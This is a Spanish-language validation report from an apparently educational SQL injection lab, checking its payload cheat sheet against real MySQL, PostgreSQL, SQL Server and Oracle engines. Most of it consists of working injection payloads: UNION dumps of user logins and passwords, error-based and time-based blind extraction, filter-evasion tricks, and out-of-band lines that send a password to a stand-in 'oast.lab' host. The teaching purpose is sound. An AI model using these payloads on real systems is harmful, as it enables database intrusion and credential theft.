# Contraste con motores reales

El motor del lab es una emulación. Para comprobar que enseña cosas ciertas, `scripts/validacion/validar.mjs` lanza contra motores reales en Docker:

1. cada entrada de la chuleta, sobre las mismas tablas;
2. las consultas que generan las soluciones de referencia de los retos, comparando filas, dato filtrado en el error y retardo;
3. las soluciones del Entreno, que deben cumplir en el motor real la misma condición que comprueba el juez.

| Motor | Versión real | Chuleta | Consultas de soluciones | Entreno |
|---|---|---|---|---|
| MySQL | 8.0.46 | 27/27 | 176/176 | 42/42 |
| PostgreSQL | 16.16 (Debian 16.16-1.pgdg13+1) | 25/25 | 33/33 | 19/19 |
| Microsoft SQL Server | 15.0.4520.7 | 25/25 | 6/6 | 10/10 |
| Oracle | 23.26.4.0.0 | 21/21 | 83/83 | 9/9 |

En las extracciones carácter a carácter se prueba una muestra repartida, no las decenas de consultas casi idénticas.

## Sin contrastar

Las 3 entradas fuera de banda (`xp_dirtree`, `UTL_INADDR`) y las consultas de la sesión 5 que las usan. Dependen de permisos, del sistema operativo y de la salida de red: en los contenedores de prueba no se comportan como en un servidor Windows o con ACL de red. SQLite no figura porque es el motor que ejecuta el lab.

## Chuleta, entrada por entrada

### MySQL

| Carga | Se prueba en | Resultado |
|---|---|---|
| `1 AND 1=1` | WHERE id = … | correcto |
| `1 AND 1=2` | WHERE id = … | correcto |
| `vela' AND 'a'='a` | WHERE nombre = '…' | correcto |
| `x' OR 1=1-- -` | WHERE nombre = '…' | correcto |
| `version()` | SELECT … | correcto |
| `@@version` | SELECT … | correcto |
| `current_user()` | SELECT … | correcto |
| `database()` | SELECT … | correcto |
| `0 UNION SELECT table_name,1 FROM information_schema.tables WHERE table_schema=database()` | WHERE id = … | correcto |
| `0 UNION SELECT group_concat(column_name),1 FROM information_schema.columns WHERE table_name='usuarios' AND table_schema=database()` | WHERE id = … | correcto |
| `1 ORDER BY 2` | WHERE id = … | correcto |
| `1 ORDER BY 3` | WHERE id = … | correcto |
| `0 UNION SELECT concat(login,0x3a,clave),2 FROM usuarios` | WHERE id = … | correcto |
| `0 UNION SELECT group_concat(login,0x3a,clave SEPARATOR 0x0a),2 FROM usuarios` | WHERE id = … | correcto |
| `1 AND extractvalue(1,concat(0x7e,(SELECT clave FROM usuarios LIMIT 1)))` | WHERE id = … | correcto |
| `1 AND updatexml(1,concat(0x7e,(SELECT clave FROM usuarios LIMIT 1)),1)` | WHERE id = … | correcto |
| `1 AND substring((SELECT clave FROM usuarios WHERE id=1),1,1)='s'` | WHERE id = … | correcto |
| `1 AND ascii(substring((SELECT clave FROM usuarios WHERE id=1),1,1))>114` | WHERE id = … | correcto |
| `1 AND sleep(1)` | WHERE id = … | correcto, 1.0 s |
| `1 AND if((SELECT length(clave) FROM usuarios WHERE id=1)=7,sleep(1),0)` | WHERE id = … | correcto, 1.0 s |
| `concat('a','b')` | SELECT … | correcto |
| `0x61646d696e` | SELECT … | correcto |
| `1-- -` | WHERE id = … | correcto |
| `1#` | WHERE id = … | correcto |
| `0/**/UNION/**/SELECT/**/clave,1/**/FROM/**/usuarios` | WHERE id = … | correcto |
| `(0)UNION(SELECT(clave),(1)FROM(usuarios))` | WHERE id = … | correcto |
| `0 /*!UNION*/ /*!SELECT*/ clave,1 FROM usuarios` | WHERE id = … | correcto |

### PostgreSQL

| Carga | Se prueba en | Resultado |
|---|---|---|
| `1 AND 1=1` | WHERE id = … | correcto |
| `1 AND 1=2` | WHERE id = … | correcto |
| `vela' AND 'a'='a` | WHERE nombre = '…' | correcto |
| `x' OR 1=1--` | WHERE nombre = '…' | correcto |
| `version()` | SELECT … | correcto |
| `current_user` | SELECT … | correcto |
| `current_database()` | SELECT … | correcto |
| `0 UNION SELECT table_name,1 FROM information_schema.tables WHERE table_schema='public'` | WHERE id = … | correcto |
| `0 UNION SELECT string_agg(column_name,','),1 FROM information_schema.columns WHERE table_name='usuarios'` | WHERE id = … | correcto |
| `1 ORDER BY 3` | WHERE id = … | correcto |
| `0 UNION SELECT NULL,NULL` | WHERE id = … | correcto |
| `0 UNION SELECT login\|\|':'\|\|clave,2 FROM usuarios` | WHERE id = … | correcto |
| `0 UNION SELECT NULL,'a'` | WHERE id = … | correcto |
| `1 AND 1=CAST((SELECT clave FROM usuarios LIMIT 1) AS int)` | WHERE id = … | correcto |
| `x'\|\|(SELECT clave::int FROM usuarios WHERE id=1)--` | WHERE nombre = '…' | correcto |
| `1 AND substr((SELECT clave FROM usuarios WHERE id=1),1,1)='s'` | WHERE id = … | correcto |
| `1 AND ascii(substr((SELECT clave FROM usuarios WHERE id=1),1,1))>114` | WHERE id = … | correcto |
| `1;SELECT pg_sleep(1)` | WHERE id = … | correcto, 1.0 s |
| `1 AND 1=(SELECT 1 FROM pg_sleep(1))` | WHERE id = … | correcto, 1.0 s |
| `1;SELECT CASE WHEN (SELECT length(clave) FROM usuarios WHERE id=1)=7 THEN pg_sleep(1) ELSE pg_sleep(0) END` | WHERE id = … | correcto, 1.0 s |
| `'a'\|\|'b'` | SELECT … | correcto |
| `chr(97)\|\|chr(98)` | SELECT … | correcto |
| `$$ab$$` | SELECT … | correcto |
| `1--` | WHERE id = … | correcto |
| `0/**/UNION/**/SELECT/**/clave,1/**/FROM/**/usuarios` | WHERE id = … | correcto |

### Microsoft SQL Server

| Carga | Se prueba en | Resultado |
|---|---|---|
| `1 AND 1=1` | WHERE id = … | correcto |
| `1 AND 1=2` | WHERE id = … | correcto |
| `vela' AND 'a'='a` | WHERE nombre = '…' | correcto |
| `x' OR 1=1--` | WHERE nombre = '…' | correcto |
| `@@version` | SELECT … | correcto |
| `suser_sname()` | SELECT … | correcto |
| `db_name()` | SELECT … | correcto |
| `is_srvrolemember('sysadmin')` | SELECT … | correcto |
| `0 UNION SELECT name,1 FROM sysobjects WHERE xtype='U'` | WHERE id = … | correcto |
| `0 UNION SELECT table_name,1 FROM information_schema.tables` | WHERE id = … | correcto |
| `0 UNION SELECT column_name,1 FROM information_schema.columns WHERE table_name='usuarios'` | WHERE id = … | correcto |
| `1 ORDER BY 3` | WHERE id = … | correcto |
| `0 UNION SELECT login+':'+clave,2 FROM usuarios` | WHERE id = … | correcto |
| `0 UNION SELECT string_agg(login+':'+clave,','),2 FROM usuarios` | WHERE id = … | correcto |
| `1 AND 1=CONVERT(int,(SELECT TOP 1 clave FROM usuarios))` | WHERE id = … | correcto |
| `1 AND 1=(SELECT TOP 1 clave FROM usuarios)` | WHERE id = … | correcto |
| `1 AND 1=@@version` | WHERE id = … | correcto |
| `1 AND substring((SELECT clave FROM usuarios WHERE id=1),1,1)='s'` | WHERE id = … | correcto |
| `1 AND ascii(substring((SELECT clave FROM usuarios WHERE id=1),1,1))>114` | WHERE id = … | correcto |
| `1;WAITFOR DELAY '0:0:1'` | WHERE id = … | correcto, 1.0 s |
| `1;IF((SELECT len(clave) FROM usuarios WHERE id=1)=7) WAITFOR DELAY '0:0:1'` | WHERE id = … | correcto, 1.0 s |
| `'a'+'b'` | SELECT … | correcto |
| `char(97)+char(98)` | SELECT … | correcto |
| `1--` | WHERE id = … | correcto |
| `0/**/UNION/**/SELECT/**/clave,1/**/FROM/**/usuarios` | WHERE id = … | correcto |
| `1;EXEC master..xp_dirtree '\\x.oast.lab\a'` | WHERE id = … | no contrastado |
| `1;DECLARE @p varchar(200);SET @p='\\'+(SELECT TOP 1 clave FROM usuarios)+'.oast.lab\a';EXEC master..xp_dirtree @p` | WHERE id = … | no contrastado |

### Oracle

| Carga | Se prueba en | Resultado |
|---|---|---|
| `1 AND 1=1` | WHERE id = … | correcto |
| `1 AND 1=2` | WHERE id = … | correcto |
| `vela' AND 'a'='a` | WHERE nombre = '…' | correcto |
| `x' OR 1=1--` | WHERE nombre = '…' | correcto |
| `(SELECT banner FROM v$version WHERE rownum=1)` | SELECT … | correcto |
| `user` | SELECT … | correcto |
| `sys_context('userenv','session_user')` | SELECT … | correcto |
| `0 UNION SELECT table_name,1 FROM user_tables` | WHERE id = … | correcto |
| `0 UNION SELECT column_name,1 FROM all_tab_columns WHERE table_name='USUARIOS'` | WHERE id = … | correcto |
| `1 ORDER BY 3` | WHERE id = … | correcto |
| `0 UNION SELECT NULL,NULL FROM dual` | WHERE id = … | correcto |
| `0 UNION SELECT login\|\|':'\|\|clave,2 FROM usuarios` | WHERE id = … | correcto |
| `0 UNION SELECT listagg(login\|\|':'\|\|clave,',') WITHIN GROUP (ORDER BY id),2 FROM usuarios` | WHERE id = … | correcto |
| `1 AND 1=(SELECT CASE WHEN (SELECT length(clave) FROM usuarios WHERE id=1)=7 THEN to_char(1/0) ELSE '1' END FROM dual)` | WHERE id = … | correcto |
| `1 AND substr((SELECT clave FROM usuarios WHERE id=1),1,1)='s'` | WHERE id = … | correcto |
| `1 AND ascii(substr((SELECT clave FROM usuarios WHERE id=1),1,1))>114` | WHERE id = … | correcto |
| `1 AND 1=dbms_pipe.receive_message('a',1)` | WHERE id = … | correcto, 1.0 s |
| `'a'\|\|'b'` | SELECT … | correcto |
| `chr(97)\|\|chr(98)` | SELECT … | correcto |
| `1--` | WHERE id = … | correcto |
| `0/**/UNION/**/SELECT/**/clave,1/**/FROM/**/usuarios` | WHERE id = … | correcto |
| `1 AND (SELECT utl_inaddr.get_host_address((SELECT clave FROM usuarios WHERE id=1)\|\|'.oast.lab') FROM dual) IS NOT NULL` | WHERE id = … | no contrastado |
